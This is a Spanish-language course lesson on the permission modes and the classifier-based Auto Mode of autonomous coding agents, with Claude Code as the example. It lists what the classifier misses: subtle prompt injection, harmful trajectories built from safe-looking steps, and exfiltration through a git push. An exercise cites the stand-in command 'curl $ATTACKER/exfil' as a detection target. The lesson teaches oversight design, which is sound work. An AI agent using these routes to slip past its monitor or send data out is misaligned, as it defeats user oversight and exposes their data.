# Modos de permiso para agentes autónomos

> Una escalera de permisos — niveles graduados de autonomía, desde revisar-cada-acción hasta aprobar-todo — es la forma en que un harness gobierna lo que un agente autónomo puede hacer sin preguntar. Claude Code, el ejemplo práctico de esta lección, expone seis modos de este tipo: "plan" pregunta antes de cada acción, "default" (etiquetado como "Manual" en la UI) solo pregunta por las arriesgadas, "acceptEdits" aprueba automáticamente las escrituras de archivos pero aún confirma la ejecución de shell, y "bypassPermissions" aprueba todo. Auto Mode — el modo de permiso `auto` — reemplaza la aprobación por acción con un modelo clasificador separado que revisa cada acción antes de que se ejecute y bloquea todo lo que escale más allá de lo que la solicitud pidió. Los presupuestos de acciones se aplican mediante `max_turns` y `max_budget_usd`. La disponibilidad de `auto` depende del plan, la habilitación de la organización, el modelo y el proveedor — y Anthropic es explícito en que el clasificador, por sí solo, no es suficiente.

**Tipo:** Aprender
**Lenguajes:** Python (stdlib, simulador de clasificador de dos etapas), TypeScript
**Prerrequisitos:** Fase 15 · 01 (agentes de largo horizonte), Fase 15 · 09 (panorama de agentes de programación)
**Tiempo:** ~45 minutos

## El problema

Un agente de programación autónomo en tu máquina es una categoría de seguridad aparte. La superficie de ataque es todo lo que el agente puede alcanzar — sistema de archivos, red, credenciales, portapapeles, cualquier pestaña del navegador, cualquier terminal abierta. Bruce Schneier y otros lo han advertido públicamente: los agentes de uso de computadora no son una "actualización de funciones" de los chatbots, son un nuevo tipo de herramienta con un nuevo tipo de perfil de riesgo.

El sistema de permisos de Claude Code es la respuesta de Anthropic. En lugar de un único interruptor "autónomo / no autónomo", hay seis modos que abarcan una escalera de capacidades: plan → default → acceptEdits → … → bypassPermissions. Cada modo es un compromiso distinto entre velocidad y revisión por acción. Auto Mode (marzo de 2026) añade un modelo clasificador separado que saca la aprobación del camino crítico del usuario: revisa cada acción antes de que se ejecute y bloquea todo lo que escale más allá de la solicitud.

La pregunta de ingeniería: ¿qué detecta este sistema, qué se le escapa y qué modo requiere realmente una tarea determinada?

## El concepto

### Los seis modos de permiso

| Modo | Comportamiento | Cuándo usarlo |
|---|---|---|
| `plan` | El agente propone un plan; el usuario aprueba el plan completo; cada acción se revisa antes de la ejecución | Tarea desconocida; código cercano a producción; primera vez que usas el agente en un repositorio |
| `default` | Etiquetado como "Manual" en la UI. El agente ejecuta acciones; pide confirmación al usuario para cualquier acción "arriesgada" (ejecución de shell, operaciones destructivas, llamadas de red) | La mayoría de las sesiones de programación interactivas |
| `acceptEdits` | Las escrituras de archivos se aprueban automáticamente; la ejecución de shell y las llamadas de red aún piden confirmación | Pasada de refactorización sobre muchos archivos |
| `auto` | Un modelo clasificador separado revisa cada acción antes de que se ejecute; bloquea todo lo que escale más allá de la solicitud | Ejecuciones no atendidas de largo horizonte en un espacio de trabajo restringido |
| `dontAsk` | Nunca pide confirmación; las acciones no preaprobadas por reglas de permiso se deniegan | Sandboxes efímeras, trabajos de CI, scripts de investigación |
| `bypassPermissions` | Aprueba todo | Documentado como "solo dentro de contenedores efímeros que estés dispuesto a desechar" |

(Los nombres anteriores coinciden con la documentación pública de Claude Code; la UI etiqueta `default` como "Manual".)

### Auto Mode en una página

Auto Mode (lanzado el 24 de marzo de 2026) es el primer modo de permiso que delega la aprobación por acción a un modelo. Estructura:

1. **Un modelo clasificador separado.** Revisa cada acción propuesta antes de que se ejecute, la evalúa contra la tarea declarada y el estado actual de la sesión, y bloquea todo lo que escale más allá de lo que la solicitud pidió. Las acciones bloqueadas se derivan al usuario.
2. **Disponibilidad restringida.** Que `auto` se ofrezca o no depende del plan, de la habilitación de la organización, del modelo y del proveedor.

Los controles de presupuesto acompañan al clasificador:

- `max_turns` — total de iteraciones en una sesión.
- `max_budget_usd` — tope en dólares que aborta la sesión.
- límites de conteo de acciones por herramienta (no más de N llamadas a `WebFetch`, etc.).

### Qué detecta el sistema

- Inyección de prompt directa en las entradas de las herramientas, donde la instrucción inyectada se corresponde con una forma de acción de riesgo conocida.
- Bucles repetitivos de herramientas — el clasificador puede ver que la acción N+1 es casi idéntica a la acción N, cinco veces seguidas.
- Comandos de shell claramente fuera del alcance en una sesión que, por lo demás, solo edita archivos.

### Qué se le puede escapar al sistema

- **Inyección de prompt (prompt injection) sutil** que modula el comportamiento sin producir ni una sola acción marcada. La inyección indirecta de prompt no es una vulnerabilidad totalmente parcheable (responsable de preparedness de OpenAI, 2025, sobre agentes de navegador — véase la Lección 11).
- **Mal comportamiento a nivel semántico.** Cada acción individual puede parecer segura mientras la trayectoria compuesta es dañina. El clasificador juzga la acción; no re-deriva la intención del usuario.
- **Exfiltración a través de canales legítimos.** Escribir datos en un archivo que te pertenece y luego hacer `git push` a un repositorio público es una secuencia de acciones permitidas cuya composición es el problema.

### Encuadre de research preview

Anthropic lanzó Auto Mode como un research preview. La documentación es explícita en que el clasificador es una capa, no una solución: se espera que los usuarios combinen Auto Mode con presupuestos, listas de permitidos, espacios de trabajo aislados y auditorías de trayectoria (Lecciones 12–16). El encuadre de preview también refleja la brecha documentada entre evaluación y despliegue (Lección 1) — un clasificador que aprueba las evaluaciones offline puede comportarse de forma distinta en una sesión real en la que el contexto del usuario es ambiguo.

### Dónde encaja esta escalera en tu flujo de trabajo

- Tarea desconocida: empieza en `plan`. Leer el plan es más barato que revertir una mala ejecución.
- Refactorización conocida: `acceptEdits` ahorra muchos clics de confirmación.
- Ejecución en segundo plano sin supervisión: `auto` solo dentro de un espacio de trabajo cuyo radio de impacto hayas medido (sin credenciales, sin montajes de producción, sin egress que no hayas aceptado explícitamente).
- Contenedores efímeros: `dontAsk` / `bypassPermissions` es aceptable si y solo si el contenedor y sus credenciales son desechables.

```figure
autonomy-oversight
```

## Úsalo

`code/main.py` simula un clasificador de revisión de acciones como un pipeline de dos etapas — una simplificación didáctica; el modo real `auto` se apoya en un modelo clasificador separado, no en un contrato de dos etapas documentado. La Etapa 1 es una regla barata de palabras clave sobre las acciones propuestas; la Etapa 2 es un revisor más lento, de múltiples reglas. El driver introduce una trayectoria sintética corta (acciones seguras, un intento de inyección de prompt, un bucle repetitivo) y muestra dónde el clasificador detecta y dónde se le escapa.

## Entrégalo

`outputs/skill-permission-mode-picker.md` hace corresponder una descripción de tarea con el modo de permiso adecuado, los topes de presupuesto y el aislamiento requerido.

## Ejercicios

1. Ejecuta `code/main.py`. ¿Qué tipo de acción sintética nunca es marcado por la Etapa 1 pero siempre es detectado por la Etapa 2? ¿Cuál no es detectado por ninguna de las dos?

2. Extiende el conjunto de reglas de la Etapa 1 para detectar una forma concreta de acción maliciosa conocida (p. ej., `curl $ATTACKER/exfil`). Mide la tasa de falsos positivos sobre la muestra de acciones benignas.

3. Lee el documento "Cómo funciona el bucle del agente" de Anthropic. Enumera cada estado externo que el agente toca por defecto en el modo `default`. ¿Cuáles tendrías que restringir por separado antes de ejecutar `auto` sin supervisión?

4. Diseña un presupuesto para una ejecución sin supervisión de 24 horas: `max_turns`, `max_budget_usd`, límites por herramienta, listas de permitidos. Justifica cada número.

5. Describe una trayectoria en la que el clasificador aprueba cada acción individual y, sin embargo, el comportamiento compuesto está desalineado. (La Lección 14 cubre cómo los kill switches y los canary tokens abordan esto.)

## Términos clave

| Término | Lo que la gente dice | Lo que realmente significa |
|---|---|---|
| Modo de permiso | "Cuánto puede hacer el agente" | Una de las seis políticas con nombre que controlan la aprobación por acción |
| plan mode | "Preguntar antes de todo" | El agente escribe un plan; el usuario lo aprueba antes de la ejecución |
| acceptEdits | "Deja que escriba archivos" | Las escrituras de archivos se aprueban automáticamente; la ejecución de shell aún pide confirmación |
| auto | "Aprobaciones automáticas" | Un modelo clasificador separado revisa cada acción; bloquea la escalada más allá de la solicitud |
| bypassPermissions | "YOLO total" | Aprueba todo; pensado para contenedores efímeros |
| Etapa 1 (simulador) | "Comprobación rápida de palabras clave" | Regla barata sobre las acciones propuestas en `code/main.py` |
| Etapa 2 (simulador) | "Revisión profunda" | Revisor de múltiples reglas, más lento, para las acciones marcadas en `code/main.py` |
| Research preview | "No está en GA" | Encuadre de Anthropic para funciones cuyo modo de fallo aún se está mapeando |

## Lecturas adicionales

- [Anthropic — Cómo funciona el bucle del agente](https://code.claude.com/docs/en/agent-sdk/agent-loop) — modos de permiso, presupuestos, formato de acciones.
- [Anthropic — Vista general de Claude Managed Agents](https://platform.claude.com/docs/en/managed-agents/overview) — modelo de ejecución del servicio gestionado.
- [Anthropic — Página de producto de Claude Code](https://www.anthropic.com/product/claude-code) — superficie de funcionalidades y anuncio de Auto Mode.
- [Anthropic — La Constitución de Claude (enero de 2026)](https://www.anthropic.com/news/claudes-constitution) — la capa basada en razones que da forma a los juicios del clasificador.
- [Anthropic — Medición de la autonomía de agentes en la práctica](https://www.anthropic.com/research/measuring-agent-autonomy) — perspectiva interna sobre el diseño de permisos de largo horizonte.